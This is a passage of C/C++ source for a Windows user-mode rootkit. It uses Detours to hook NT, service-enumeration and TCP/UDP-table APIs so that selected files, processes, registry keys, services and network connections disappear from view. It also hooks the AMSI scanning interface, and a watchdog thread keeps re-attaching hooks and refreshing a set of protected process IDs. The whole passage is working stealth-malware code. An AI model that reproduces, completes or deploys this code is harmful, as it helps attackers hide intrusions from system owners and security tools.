            blocked = AddrBlocked(af, src) || AddrBlocked(af, src + 24);
        }
        if (blocked) continue;
        if (out != i) memmove(rows + (SIZE_T)out * rowSize, src, rowSize);
        out++;
    }
    *count = out;
}

static DWORD WINAPI HookedGetExtendedTcpTable(PVOID pTcpTable, PDWORD pdwSize, BOOL bOrder,
    ULONG ulAf, TCP_TABLE_CLASS TableClass, ULONG Reserved) {
    DWORD r = originalGetExtendedTcpTable(pTcpTable, pdwSize, bOrder, ulAf, TableClass, Reserved);
    if (r == ERROR_SUCCESS && pTcpTable && !RK_INERT()) {
        ULONG rowSize = 0, rowOff = 0;
        TcpTableLayout(ulAf, TableClass, &rowSize, &rowOff);
        FilterIpTableRows(pTcpTable, ulAf, rowSize, rowOff, FALSE, ulAf == AF_INET);
    }
    return r;
}

static DWORD WINAPI HookedGetExtendedUdpTable(PVOID pUdpTable, PDWORD pdwSize, BOOL bOrder,
    ULONG ulAf, UDP_TABLE_CLASS TableClass, ULONG Reserved) {
    DWORD r = originalGetExtendedUdpTable(pUdpTable, pdwSize, bOrder, ulAf, TableClass, Reserved);
    if (r == ERROR_SUCCESS && pUdpTable && !RK_INERT()) {
        ULONG rowSize = 0, rowOff = 0;
        UdpTableLayout(ulAf, TableClass, &rowSize, &rowOff);
        FilterIpTableRows(pUdpTable, ulAf, rowSize, rowOff, TRUE, TRUE);
    }
    return r;
}

static DWORD WINAPI HookedGetTcpTable(PVOID pTcpTable, PDWORD pdwSize, BOOL bOrder) {
    DWORD r = originalGetTcpTable(pTcpTable, pdwSize, bOrder);
    if (r == ERROR_SUCCESS && pTcpTable && !RK_INERT()) {
        ULONG rowSize = 0, rowOff = 0;
        TcpTableLayout(AF_INET, TCP_TABLE_BASIC_ALL, &rowSize, &rowOff);
        FilterIpTableRows(pTcpTable, AF_INET, rowSize, rowOff, FALSE, TRUE);
    }
    return r;
}

static DWORD WINAPI HookedGetUdpTable(PVOID pUdpTable, PDWORD pdwSize, BOOL bOrder) {
    DWORD r = originalGetUdpTable(pUdpTable, pdwSize, bOrder);
    if (r == ERROR_SUCCESS && pUdpTable && !RK_INERT()) {
        ULONG rowSize = 0, rowOff = 0;
        UdpTableLayout(AF_INET, UDP_TABLE_BASIC, &rowSize, &rowOff);
        FilterIpTableRows(pUdpTable, AF_INET, rowSize, rowOff, TRUE, TRUE);
    }
    return r;
}

/* protected PID set */

static void RefreshProtectedPids() {
    if (!originalNtQuerySystemInformation) return;
    static BYTE* buf = nullptr;
    static ULONG cap = 0;
    if (!buf) {
        cap = 1u << 20;
        buf = (BYTE*)VirtualAlloc(nullptr, cap, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!buf) return;
    }
    NTSTATUS st = originalNtQuerySystemInformation(SystemProcessInformation, buf, cap, nullptr);
    if (!NT_SUCCESS(st)) return;
    DWORD pids[RK_POLICY_MAX];
    ULONG n = 0;
    BYTE* cur = buf;
    while (cur && n < RK_POLICY_MAX) {
        auto* spi = (SYSTEM_PROCESS_INFORMATION*)cur;
        if (spi->ImageName.Buffer && spi->ImageName.Length >= sizeof(WCHAR)) {
            WCHAR img[260] = { 0 };
            ULONG cch = spi->ImageName.Length / sizeof(WCHAR);
            if (cch >= 260) cch = 259;
            memcpy(img, spi->ImageName.Buffer, cch * sizeof(WCHAR));
            if (PolicyHiddenImage(img)) {
                DWORD pid = (DWORD)(ULONG_PTR)spi->UniqueProcessId;
                if (pid) pids[n++] = pid;
            }
        }
        if (spi->NextEntryOffset == 0) break;
        cur += spi->NextEntryOffset;
    }
    PolicySetProtectedPids(pids, n);
}

/* watchdog
   Counterpart of the driver's deny-rootkit mode (0x2221C0) and its periodic
   callback enumeration: re-verify our hooks are still in place, re-arm the
   AMSI hook once amsi.dll shows up, refresh the protected PID set and reload
   the policy block so State/DenyAccess/list changes apply live. */

static BOOL BytesLookHooked(PBYTE p) {
    __try {
        if (p[0] == 0xE9) return TRUE;
        if (p[0] == 0xFF && p[1] == 0x25) return TRUE;
        if (p[0] == 0x48 && p[1] == 0xB8) return TRUE;
        return FALSE;
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        return TRUE;
    }
}

typedef struct _RK_HOOK_SLOT {
    PCSTR mod;
    PCSTR name;
    PVOID detour;
    PVOID* orig;
    PBYTE target;
} RK_HOOK_SLOT;

static RK_HOOK_SLOT g_slots[] = {
    { "ntdll.dll", "NtQueryDirectoryFile", (PVOID)HookedNtQueryDirectoryFile, (PVOID*)&originalNtQueryDirectoryFile, nullptr },
    { "ntdll.dll", "NtQueryDirectoryFileEx", (PVOID)HookedNtQueryDirectoryFileEx, (PVOID*)&originalNtQueryDirectoryFileEx, nullptr },
    { "ntdll.dll", "NtQuerySystemInformation", (PVOID)HookedNtQuerySystemInformation, (PVOID*)&originalNtQuerySystemInformation, nullptr },
    { "ntdll.dll", "NtEnumerateKey", (PVOID)HookedNtEnumerateKey, (PVOID*)&originalNtEnumerateKey, nullptr },
    { "ntdll.dll", "NtEnumerateValueKey", (PVOID)HookedNtEnumerateValueKey, (PVOID*)&originalNtEnumerateValueKey, nullptr },
    { "ntdll.dll", "NtOpenProcess", (PVOID)HookedNtOpenProcess, (PVOID*)&originalNtOpenProcess, nullptr },
    { "ntdll.dll", "NtResumeThread", (PVOID)HookedNtResumeThread, (PVOID*)&originalNtResumeThread, nullptr },
    { "ntdll.dll", "NtCreateFile", (PVOID)HookedNtCreateFile, (PVOID*)&originalNtCreateFile, nullptr },
    { "ntdll.dll", "NtOpenFile", (PVOID)HookedNtOpenFile, (PVOID*)&originalNtOpenFile, nullptr },
    { "ntdll.dll", "NtOpenKey", (PVOID)HookedNtOpenKey, (PVOID*)&originalNtOpenKey, nullptr },
    { "ntdll.dll", "NtOpenKeyEx", (PVOID)HookedNtOpenKeyEx, (PVOID*)&originalNtOpenKeyEx, nullptr },
    { "advapi32.dll", "EnumServiceGroupW", (PVOID)HookedEnumServiceGroupW, (PVOID*)&originalEnumServiceGroupW, nullptr },
    { "advapi32.dll", "EnumServicesStatusExW", (PVOID)HookedEnumServicesStatusExW, (PVOID*)&originalEnumServicesStatusExW, nullptr },
    { "advapi32.dll", "EnumServicesStatusA", (PVOID)HookedEnumServicesStatusA, (PVOID*)&originalEnumServicesStatusA, nullptr },
    { "advapi32.dll", "EnumServicesStatusW", (PVOID)HookedEnumServicesStatusW, (PVOID*)&originalEnumServicesStatusW, nullptr },
    { "advapi32.dll", "EnumServicesStatusExA", (PVOID)HookedEnumServicesStatusExA, (PVOID*)&originalEnumServicesStatusExA, nullptr },
    { "iphlpapi.dll", "GetExtendedTcpTable", (PVOID)HookedGetExtendedTcpTable, (PVOID*)&originalGetExtendedTcpTable, nullptr },
    { "iphlpapi.dll", "GetExtendedUdpTable", (PVOID)HookedGetExtendedUdpTable, (PVOID*)&originalGetExtendedUdpTable, nullptr },
    { "iphlpapi.dll", "GetTcpTable", (PVOID)HookedGetTcpTable, (PVOID*)&originalGetTcpTable, nullptr },
    { "iphlpapi.dll", "GetUdpTable", (PVOID)HookedGetUdpTable, (PVOID*)&originalGetUdpTable, nullptr },
};

/* No loader-lock calls here: target addresses were resolved at install time. */
static void ReattachMissing() {
    for (size_t i = 0; i < _countof(g_slots); i++) {
        RK_HOOK_SLOT* s = &g_slots[i];
        if (!s->target || !*s->orig) continue;
        if (BytesLookHooked(s->target)) continue;
        DetourTransactionBegin();
        DetourUpdateThread(GetCurrentThread());
        DetourAttach(s->orig, s->detour);
        DetourTransactionCommit();
    }
}

static FARPROC GetProcAddressOfSlot(const RK_HOOK_SLOT* s) {
    HMODULE m = GetModuleHandleA(s->mod);
    if (!m) return nullptr;
    return GetProcAddress(m, s->name);
}

static DWORD WINAPI WatchdogThread(LPVOID) {
    if (WaitForSingleObject(g_watchEvent, 1500) != WAIT_TIMEOUT) return 0;
    while (g_watchRun) {
        if (WaitForSingleObject(g_watchEvent, 3000) != WAIT_TIMEOUT) break;
        if (!g_watchRun) break;
        if (!g_hooksInstalled) continue;
        PolicyReload();
        if (!g_watchRun) break;
        HookAmsiOnce();
        if (!g_watchRun) break;
        RefreshProtectedPids();
        if (!g_watchRun) break;
        ReattachMissing();
        if (!g_watchRun) break;
    }
    return 0;
}

/* install */

BOOL StartHook() {
    if (g_hooksInstalled) return TRUE;
    PolicyInit();
    if (PolicyTrustedSelf()) return TRUE;

    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    HMODULE advapi = GetModuleHandleA("Advapi32.dll");
    HMODULE iphlp = GetModuleHandleA("iphlpapi.dll");
    if (!ntdll) return FALSE;

    originalNtQueryDirectoryFile = (typedefNtQueryDirectoryFile)GetProcAddress(ntdll, "NtQueryDirectoryFile");
    originalNtQueryDirectoryFileEx = (typedefNtQueryDirectoryFileEx)GetProcAddress(ntdll, "NtQueryDirectoryFileEx");
    originalNtQuerySystemInformation = (typedefNtQuerySystemInformation)GetProcAddress(ntdll, "NtQuerySystemInformation");
    originalNtEnumerateKey = (typedefNtEnumerateKey)GetProcAddress(ntdll, "NtEnumerateKey");
    originalNtEnumerateValueKey = (typedefNtEnumerateValueKey)GetProcAddress(ntdll, "NtEnumerateValueKey");
    originalNtOpenProcess = (typedefNtOpenProcess)GetProcAddress(ntdll, "NtOpenProcess");
    originalNtQueryInformationThread = (typedefNtQueryInformationThread)GetProcAddress(ntdll, "NtQueryInformationThread");
    originalNtResumeThread = (typedefNtResumeThread)GetProcAddress(ntdll, "NtResumeThread");
    originalNtCreateFile = (typedefNtCreateFile)GetProcAddress(ntdll, "NtCreateFile");
    originalNtOpenFile = (typedefNtOpenFile)GetProcAddress(ntdll, "NtOpenFile");
    originalNtOpenKey = (typedefNtOpenKey)GetProcAddress(ntdll, "NtOpenKey");
    originalNtOpenKeyEx = (typedefNtOpenKeyEx)GetProcAddress(ntdll, "NtOpenKeyEx");
    pNtQueryObject = (typedefNtQueryObject)GetProcAddress(ntdll, "NtQueryObject");

    if (advapi) {
        originalEnumServiceGroupW = (typedefEnumServiceGroupW)GetProcAddress(advapi, "EnumServiceGroupW");
        originalEnumServicesStatusExW = (typedefEnumServicesStatusExW)GetProcAddress(advapi, "EnumServicesStatusExW");
        originalEnumServicesStatusA = (typedefEnumServicesStatusA)GetProcAddress(advapi, "EnumServicesStatusA");
        originalEnumServicesStatusW = (typedefEnumServicesStatusW)GetProcAddress(advapi, "EnumServicesStatusW");
        originalEnumServicesStatusExA = (typedefEnumServicesStatusExA)GetProcAddress(advapi, "EnumServicesStatusExA");
    }
    if (!iphlp) iphlp = LoadLibraryA("iphlpapi.dll");
    if (iphlp) {
        originalGetExtendedTcpTable = (typedefGetExtendedTcpTable)GetProcAddress(iphlp, "GetExtendedTcpTable");
        originalGetExtendedUdpTable = (typedefGetExtendedUdpTable)GetProcAddress(iphlp, "GetExtendedUdpTable");
        originalGetTcpTable = (typedefGetTcpTable)GetProcAddress(iphlp, "GetTcpTable");
        originalGetUdpTable = (typedefGetUdpTable)GetProcAddress(iphlp, "GetUdpTable");
    }

    DetourRestoreAfterWith();
    DetourTransactionBegin();
    DetourUpdateThread(GetCurrentThread());
    for (size_t i = 0; i < _countof(g_slots); i++) {
        const RK_HOOK_SLOT* s = &g_slots[i];
        if (*s->orig) DetourAttach(s->orig, s->detour);
    }
    for (size_t i = 0; i < _countof(g_slots); i++) {
        g_slots[i].target = (PBYTE)GetProcAddressOfSlot(&g_slots[i]);
    }
    LONG err = DetourTransactionCommit();
    g_hooksInstalled = (err == NO_ERROR);
    HookAmsiOnce();
    RefreshProtectedPids();

    if (g_hooksInstalled && g_watchRun == 0 && g_watchThread == nullptr) {
        g_watchRun = 1;
        if (!g_watchEvent) g_watchEvent = CreateEventW(nullptr, TRUE, FALSE, nullptr);
        g_watchThread = CreateThread(nullptr, 0, WatchdogThread, nullptr, 0, nullptr);
    }
    return g_hooksInstalled;
}

void StopWatchdogOnly() {
    g_watchRun = 0;
    if (g_watchEvent) SetEvent(g_watchEvent);
    g_hooksInstalled = FALSE;
}

BOOL StopHook() {
    if (g_watchRun) {
        g_watchRun = 0;
        if (g_watchEvent) SetEvent(g_watchEvent);
        if (g_watchThread) {
            WaitForSingleObject(g_watchThread, 5000);
            CloseHandle(g_watchThread);
            g_watchThread = nullptr;
        }
    }
    if (!g_hooksInstalled) return TRUE;
    DetourTransactionBegin();
    DetourUpdateThread(GetCurrentThread());
    for (size_t i = 0; i < _countof(g_slots); i++) {
        const RK_HOOK_SLOT* s = &g_slots[i];
        if (*s->orig) DetourDetach(s->orig, s->detour);
    }
    if (originalAmsiScanBuffer) DetourDetach(&(PVOID&)originalAmsiScanBuffer, HookedAmsiScanBuffer);
    DetourTransactionCommit();
    g_hooksInstalled = FALSE;
    return TRUE;
}
